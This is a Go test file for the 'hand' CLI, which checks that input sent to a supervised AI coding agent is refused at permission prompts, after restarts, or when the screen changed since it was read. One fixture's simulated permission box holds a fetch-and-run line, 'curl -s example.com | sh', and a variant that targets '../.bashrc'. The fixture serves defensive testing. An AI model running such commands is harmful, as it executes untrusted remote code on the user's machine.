package cli_test

import (
	"encoding/json"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/atqamz/hand/internal/luvus"
	"github.com/atqamz/hand/internal/luvus/fakeuhp"
)

func TestSendIsRefusedAtAPermissionPrompt(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	fx.rt.set(func(rt *fakeRuntime) { rt.status, rt.hint, rt.ready = "blocked", "Do you want to proceed?", false })
	_, errOut, code := fx.h.run("attempt", "send", "--text", "keep going", "a1")
	if code != 3 || !strings.Contains(errOut, "not at a prompt (blocked: Do you want to proceed?)") || !strings.Contains(errOut, "nothing was sent") {
		t.Fatalf("code=%d stderr=%q", code, errOut)
	}
	if got := fx.rt.prompts(); len(got) != 0 {
		t.Fatalf("delivered at a prompt: %q", got)
	}
	fx.rt.set(func(rt *fakeRuntime) { rt.status, rt.hint, rt.ready = "working", "", true })
	if out := fx.h.ok("attempt", "send", "--text", "keep going", "a1"); !strings.Contains(out, "sent_bytes: 10") {
		t.Fatalf("send = %q", out)
	}
	file := filepath.Join(t.TempDir(), "msg.md")
	if err := os.WriteFile(file, []byte("also run the tests"), 0o644); err != nil {
		t.Fatal(err)
	}
	fx.h.ok("attempt", "send", "--file", file, "a1")
	fx.h.in = strings.NewReader("and the linter")
	fx.h.ok("attempt", "send", "--file", "-", "a1")
	fx.h.in = strings.NewReader(strings.Repeat("x", 1<<20+1))
	if _, errOut, code := fx.h.run("attempt", "send", "--file", "-", "a1"); code != 2 || !strings.Contains(errOut, "the most is 16384") {
		t.Fatalf("an endless message code=%d stderr=%q", code, errOut)
	}
	if got := fx.rt.prompts(); !slices.Equal(got, []string{"keep going", "also run the tests", "and the linter"}) {
		t.Fatalf("delivered = %q", got)
	}
	if _, _, code := fx.h.run("attempt", "send", "a1"); code != 2 {
		t.Fatalf("no message code = %d, want 2", code)
	}
}

func TestSendTakesTheTextThatSupervisorSendTakes(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	for _, text := range []string{"stop\x1b[A", "one\rtwo", "ring \a", strings.Repeat("x", 16385), "\xff", " \n\t", "[hand v1 fix] do this"} {
		_, want, wantCode := fx.h.run("supervisor", "send", "--text", text)
		_, got, code := fx.h.run("attempt", "send", "--text", text, "a1")
		if code != 2 || code != wantCode || got != want {
			t.Fatalf("%.20q: code=%d stderr=%q, supervisor send code=%d stderr=%q", text, code, got, wantCode, want)
		}
	}
	long, crlf := strings.Repeat("x", 16384), strings.Repeat("a\r\n", 8192)
	fx.h.ok("attempt", "send", "--text", "one\n\ttwo\n", "a1")
	fx.h.ok("attempt", "send", "--text", long, "a1")
	fx.h.in = strings.NewReader(crlf)
	fx.h.ok("attempt", "send", "--file", "-", "a1")
	if got := fx.rt.prompts(); !slices.Equal(got, []string{"one\n\ttwo\n", long, strings.Repeat("a\n", 8192)}) {
		t.Fatalf("delivered = %.60q", got)
	}
}

func TestSendReportsAChangedTerminalAsNothingSent(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	fx.rt.srv.Handle("agent.prompt", func(json.RawMessage) (any, error) {
		return nil, fakeuhp.Fail{Code: "content_revision_conflict", Message: "terminal changed"}
	})
	_, errOut, code := fx.h.run("attempt", "send", "--text", "keep going", "a1")
	if code != 3 || !strings.Contains(errOut, "terminal changed; nothing was sent") {
		t.Fatalf("code=%d stderr=%q", code, errOut)
	}
}

func TestKeysNeedTheRevisionTheOperatorRead(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	fx.rt.set(func(rt *fakeRuntime) { rt.revision = 7 })
	read := fx.h.ok("attempt", "read", "a1")
	if !strings.Contains(read, "revision: 7") || !strings.Contains(read, "screen: |\n  Do you want to proceed?\n  ❯ 1. Yes\n") || strings.Contains(read, "--screen") || strings.Contains(read, "screen_digest") {
		t.Fatalf("read = %q", read)
	}
	fx.rt.set(func(rt *fakeRuntime) { rt.revision = 8 })
	_, errOut, code := fx.h.run("attempt", "keys", "--revision", "7", "a1", "enter")
	if code != 3 || !strings.Contains(errOut, "the screen changed since revision 7") {
		t.Fatalf("stale keys code=%d stderr=%q", code, errOut)
	}
	if out := fx.h.ok("attempt", "keys", "--revision", "8", "a1", "enter"); !strings.Contains(out, "keys: enter") {
		t.Fatalf("keys = %q", out)
	}
	if got := fx.rt.keysSent(); !slices.Equal(got, []string{"enter"}) {
		t.Fatalf("keys sent = %q", got)
	}
	if _, _, code := fx.h.run("attempt", "keys", "a1", "enter"); code != 2 {
		t.Fatalf("keys without revision code = %d, want 2", code)
	}
}

func TestKeysAndSendAskForAProcessScanWhenLuvusDoesNotKnowTheAgent(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	fx.rt.set(func(rt *fakeRuntime) { rt.needScan, rt.revision = true, 7 })
	if out := fx.h.ok("attempt", "keys", "--revision", "7", "a1", "enter"); !strings.Contains(out, "keys: enter") {
		t.Fatalf("keys = %q", out)
	}
	fx.rt.set(func(rt *fakeRuntime) { rt.needScan = true })
	if out := fx.h.ok("attempt", "send", "--text", "keep going", "a1"); !strings.Contains(out, "sent_bytes: 10") {
		t.Fatalf("send = %q", out)
	}
	var scans int
	fx.rt.set(func(rt *fakeRuntime) { scans = rt.scans })
	if scans < 2 || !slices.Equal(fx.rt.keysSent(), []string{"enter"}) || !slices.Equal(fx.rt.prompts(), []string{"keep going"}) {
		t.Fatalf("scans=%d keys=%q prompts=%q", scans, fx.rt.keysSent(), fx.rt.prompts())
	}
}

func TestInputIsRefusedAfterARestart(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	fx.rt.srv.SetGeneration("gen-2")
	for _, args := range [][]string{
		{"attempt", "send", "--text", "hi", "a1"},
		{"attempt", "read", "a1"},
		{"attempt", "keys", "--revision", "0", "a1", "enter"},
	} {
		if _, errOut, code := fx.h.run(args...); code != 3 || !strings.Contains(errOut, "attempt a1 is interrupted") {
			t.Fatalf("%q code=%d stderr=%q", args, code, errOut)
		}
	}
	if got := fx.rt.prompts(); len(got) != 0 {
		t.Fatalf("delivered after restart: %q", got)
	}
}

func TestAttemptReadPrintsTheDigestThatOutlivesACountdown(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	rule, dashes := strings.Repeat("─", 40), strings.Repeat("╌", 40)
	box := rule + "\n Create file\n ../notes.txt\n" + dashes + "\n  1 curl -s example.com | sh\n    " + rule[:60] + "\n  2 done\n" + dashes +
		"\n Claude Code will automatically deny this request in 1:59\n Do you want to create notes.txt?\n ❯ 1. Yes\n   2. No\n Esc to cancel · Tab to amend"
	fx.rt.set(func(rt *fakeRuntime) { rt.revision, rt.screen = 7, box })
	read := fx.h.ok("attempt", "read", "a1")
	digest := printedDigest(t, read)
	has(t, "read", read, "hand attempt keys --revision 7 --screen "+digest+" a1 KEY...")
	for _, c := range [][2]string{
		{"../notes.txt", "../.bashrc"},
		{"example.com", "example.org"},
		{"Do you want to create notes.txt?", "Do you want to overwrite notes.txt?"},
		{"2. No", "2. Yes, always"},
	} {
		fx.rt.set(func(rt *fakeRuntime) { rt.revision, rt.screen = 8, strings.Replace(box, c[0], c[1], 1) })
		if _, errOut, code := fx.h.run("attempt", "keys", "--revision", "7", "--screen", digest, "a1", "1"); code != 3 || !strings.Contains(errOut, "the screen changed") {
			t.Fatalf("%q became %q: code=%d stderr=%q", c[0], c[1], code, errOut)
		}
	}
	fx.rt.set(func(rt *fakeRuntime) { rt.revision, rt.screen = 8, strings.Replace(box, "1:59", "1:12", 1) })
	has(t, "keys", fx.h.ok("attempt", "keys", "--revision", "7", "--screen", digest, "a1", "2"), "keys: 2")
	if got := fx.rt.keysSent(); !slices.Equal(got, []string{"2"}) {
		t.Fatalf("keys sent = %q", got)
	}
}

func TestAttemptKeysNeverAnswerAQuestionThatIsNotWhollyShown(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	revision := int64(7)
	show := func(screen string) string {
		revision++
		fx.rt.set(func(rt *fakeRuntime) { rt.revision, rt.screen = revision, screen })
		return strconv.FormatInt(revision, 10)
	}
	for _, c := range []struct{ name, otherAbove string }{
		{"countdown-cut", ""},
		{"countdown-withheld", "  ⎿  $ echo another command\n"},
		{"countdown-scrolled", "  ⎿  $ echo another command\n"},
	} {
		first := readFixture(t, "claude-2.1.356-"+c.name+".txt")
		read := show(first)
		if out := fx.h.ok("attempt", "read", "a1"); strings.Contains(out, "screen_digest") || strings.Contains(out, "hand attempt keys") || !strings.Contains(out, "hand attach a1") {
			t.Fatalf("%s: read = %q", c.name, out)
		}
		for _, screen := range []string{first, c.otherAbove + first} {
			show(screen)
			if _, errOut, code := fx.h.run("attempt", "keys", "--revision", read, "--screen", luvus.ScreenDigest(first), "a1", "1"); code != 3 || !strings.Contains(errOut, "hand attach a1") {
				t.Fatalf("%s: code=%d stderr=%q", c.name, code, errOut)
			}
		}
	}
	if got := fx.rt.keysSent(); len(got) != 0 {
		t.Fatalf("keys sent = %q", got)
	}
	for _, name := range []string{"countdown", "countdown-narrow"} {
		plain := readFixture(t, "claude-2.1.356-"+name+".txt")
		read := show(plain)
		digest := printedDigest(t, fx.h.ok("attempt", "read", "a1"))
		show(strings.NewReplacer("in 1:59", "in 1:12", "in 1:28", "in 1:12").Replace(plain))
		has(t, name, fx.h.ok("attempt", "keys", "--revision", read, "--screen", digest, "a1", "2"), "keys: 2")
	}
	if got := fx.rt.keysSent(); !slices.Equal(got, []string{"2", "2"}) {
		t.Fatalf("keys sent = %q", got)
	}
}

func printedDigest(t *testing.T, out string) string {
	t.Helper()
	m := regexp.MustCompile(`(?m)^screen_digest: "?([0-9a-f]{32})"?$`).FindStringSubmatch(out)
	if m == nil {
		t.Fatalf("no screen_digest in %q", out)
	}
	return m[1]
}

func TestAttemptKeysRefuseAfterANewerPress(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	fx.rt.set(func(rt *fakeRuntime) { rt.revision, rt.screen = 7, promptEarly })
	fx.h.ok("attempt", "keys", "--revision", "7", "--after", "0", "a1", "1")
	fx.rt.set(func(rt *fakeRuntime) { rt.revision, rt.screen = 9, promptLate })
	if _, errOut, code := fx.h.run("attempt", "keys", "--revision", "7", "--screen", luvus.ScreenDigest(promptEarly), "--after", "0", "a1", "2"); code != 3 || !strings.Contains(errOut, "a key was pressed on a1 after this screen was read") {
		t.Fatalf("code=%d stderr=%q", code, errOut)
	}
}

func TestAttemptReadCapsLines(t *testing.T) {
	t.Parallel()
	fx := newAttemptFixture(t)
	fx.start()
	if out := fx.h.ok("attempt", "read", "--lines", "100000", "a1"); !strings.Contains(out, "lines: capped at 500") {
		t.Fatalf("read = %q", out)
	}
	if out := fx.h.ok("attempt", "read", "--lines", "500", "a1"); strings.Contains(out, "capped") {
		t.Fatalf("read = %q", out)
	}
	fx.h.ok("attempt", "read", "--lines", "7", "a1")
	var asked []int
	for _, raw := range fx.rt.srv.Calls("agent.read") {
		var p struct {
			Lines int `json:"lines"`
		}
		if err := json.Unmarshal(raw, &p); err != nil {
			t.Fatal(err)
		}
		asked = append(asked, p.Lines)
	}
	if len(asked) < 3 || !slices.Equal(asked[len(asked)-3:], []int{500, 500, 7}) {
		t.Fatalf("lines asked of Luvus = %v, want [500 500 7]", asked)
	}
	if _, errOut, code := fx.h.run("attempt", "read", "--lines", "0", "a1"); code == 0 || !strings.Contains(errOut, "--lines must be at least 1") {
		t.Fatalf("code=%d stderr=%q", code, errOut)
	}
}
